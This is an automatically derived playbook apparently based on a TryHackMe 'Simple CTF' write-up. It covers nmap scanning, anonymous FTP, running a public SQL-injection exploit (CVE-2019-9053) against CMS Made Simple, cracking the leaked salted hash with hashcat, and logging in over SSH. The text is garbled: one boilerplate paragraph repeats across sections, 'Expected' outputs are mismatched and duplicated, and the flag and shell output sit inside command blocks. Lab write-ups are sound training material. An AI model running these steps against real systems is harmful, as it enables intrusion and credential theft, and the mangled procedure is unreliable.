# Simple CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F5268481CF214A35`
> Repository: migueltc13/TryHackMe
> Original path: write-ups/level2/Simple CTF/README.md
> Source: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level2/Simple%20CTF/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Version: vsftpd 3.0.3 Anonymous FTP login allowed Control connection is plain text (ASCII) Anonymous login: ConnectorException: Error getting FTP files: Error from FTP Server, 550 Failed to change directory. This error means the specified remote directory does not exist. However it is important to understand how this value should be configured. Code 229: Extended Passive Mode Connected with nc: nc $IP 43236

## Concept

Version: vsftpd 3.0.3 Anonymous FTP login allowed Control connection is plain text (ASCII) Anonymous login: ConnectorException: Error getting FTP files: Error from FTP Server, 550 Failed to change directory. This error means the specified remote directory does not exist. However it is important to understand how this value should be configured. Code 229: Extended Passive Mode Connected with nc: nc $IP 43236

## Objective

Reproduce the documented solution for Simple CTF and recover the flag.

## Prerequisites

- Install: sudo apt install python2 python-pip

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- nmap
- ftp 21
- ftp 21 (command 2)
- ftp 21 (command 3)

## Tools

nmap, gobuster, netcat, python, file, hashcat

## Phases

### analysis: nmap

Perform the documented nmap step.

```bash
map -p- -Pn -A -T5 $IP
```

**Expected:** Starting Nmap 7.80 ( https://nmap.org ) at 2023-04-04 16:12 WEST
Nmap scan report for {target_ip}
Host is up (0.075s latency).

PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: TIMEOUT
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:{target_ip}
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status

80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
| http-robots.txt: 2 disallowed entries 
|_/ /openemr-5_0_1_3 
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works

2222/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|

### analysis: ftp 21

Version: vsftpd 3.0.3 Anonymous FTP login allowed Control connection is plain text (ASCII) Anonymous login: ConnectorException: Error getting FTP files: Error from FTP Server, 550 Failed to change directory. This error means the specified remote directory does not exist. However it is important to understand how this value should be configured. Code 229: Extended Passive Mode Connected with nc: nc $IP 43236

```bash
ftp anonymous@$IP
```

**Expected:** ...
200 EPRT command successful. Consider using EPSV.
150 Here comes the directory listing.
drwxr-xr-x    2 ftp      ftp          4096 Aug 17  2019 pub
226 Directory send OK.
...

### analysis: ftp 21 (command 2)

Version: vsftpd 3.0.3 Anonymous FTP login allowed Control connection is plain text (ASCII) Anonymous login: ConnectorException: Error getting FTP files: Error from FTP Server, 550 Failed to change directory. This error means the specified remote directory does not exist. However it is important to understand how this value should be configured. Code 229: Extended Passive Mode Connected with nc: nc $IP 43236

Documented artifact:
Connected to {target_ip}.
220 (vsFTPd 3.0.3)
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls -la
ftp> cd /home
550 Failed to change directory.
ftp> cd /var/www/html
550 Failed to change directory.

**Expected:** ...
200 EPRT command successful. Consider using EPSV.
150 Here comes the directory listing.
drwxr-xr-x    2 ftp      ftp          4096 Aug 17  2019 pub
226 Directory send OK.
...

### analysis: ftp 21 (command 3)

Version: vsftpd 3.0.3 Anonymous FTP login allowed Control connection is plain text (ASCII) Anonymous login: ConnectorException: Error getting FTP files: Error from FTP Server, 550 Failed to change directory. This error means the specified remote directory does not exist. However it is important to understand how this value should be configured. Code 229: Extended Passive Mode Connected with nc: nc $IP 43236

Documented artifact:
ftp> ls
229 Entering Extended Passive Mode (|||43236|)
...

**Expected:** ...
200 EPRT command successful. Consider using EPSV.
150 Here comes the directory listing.
drwxr-xr-x    2 ftp      ftp          4096 Aug 17  2019 pub
226 Directory send OK.
...

### exploitation: Exploit

Found /simple with gobuster. This site is powered by CMS Made Simple version 2.2.8 Search CMS Made Simple CVEs (34 entries) SQL injection vulnerability CVE-2019-9053 Downloaded 46635.py from exploit-db.com Time to crack the salted hash with hashcat GTFOBins Vim

```bash
sudo apt install python2 python-pip
python2 -m pip install requests termcolor
python2 46635.py -u http://$IP/simple
```

**Expected:** [+] Salt for password found: 1dac0d92e9fa6bb2
[+] Username found: mitch
[+] Email found: 9
[+] Password found: 0c01f4468bd75d7a84c7eb73846e8d96
...
0c01f4468bd75d7a84c7eb73846e8d96:1dac0d92e9fa6bb2:secret

### exploitation: Exploit (command 2)

Found /simple with gobuster. This site is powered by CMS Made Simple version 2.2.8 Search CMS Made Simple CVEs (34 entries) SQL injection vulnerability CVE-2019-9053 Downloaded 46635.py from exploit-db.com Time to crack the salted hash with hashcat GTFOBins Vim

```bash
hashcat -O -a 0 -m 20 0c01f4468bd75d7a84c7eb73846e8d96:1dac0d92e9fa6bb2 ~/wordlists/rockyou.txt
```

**Expected:** [+] Salt for password found: 1dac0d92e9fa6bb2
[+] Username found: mitch
[+] Email found: 9
[+] Password found: 0c01f4468bd75d7a84c7eb73846e8d96
...
0c01f4468bd75d7a84c7eb73846e8d96:1dac0d92e9fa6bb2:secret

### exploitation: Exploit (command 3)

Found /simple with gobuster. This site is powered by CMS Made Simple version 2.2.8 Search CMS Made Simple CVEs (34 entries) SQL injection vulnerability CVE-2019-9053 Downloaded 46635.py from exploit-db.com Time to crack the salted hash with hashcat GTFOBins Vim

```bash
ssh -p 2222 mitch@$IP
cat user.txt
G00d j0b, keep up!
/bin/bash
mitch@Machine:/$ cd /home
mitch@Machine:/home$ ll
total 16
drwxr-xr-x  4 root    root    4096 aug 17  2019 ./
drwxr-xr-x 23 root    root    4096 aug 19  2019 ../
drwxr-x---  3 mitch   mitch   4096 aug 19  2019 mitch/
drwxr-x--- 16 sunbath sunbath 4096 aug 19  2019 sunbath/
```

**Expected:** [+] Salt for password found: 1dac0d92e9fa6bb2
[+] Username found: mitch
[+] Email found: 9
[+] Password found: 0c01f4468bd75d7a84c7eb73846e8d96
...
0c01f4468bd75d7a84c7eb73846e8d96:1dac0d92e9fa6bb2:secret

## Source

- Repository: `migueltc13/TryHackMe`
- Path: `write-ups/level2/Simple CTF/README.md`
- Commit: `8fb919cacbb383a53c34f8f3dc20c5e82af2760a`
- URL: https://github.com/migueltc13/TryHackMe/blob/8fb919cacbb383a53c34f8f3dc20c5e82af2760a/write-ups/level2/Simple%20CTF/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
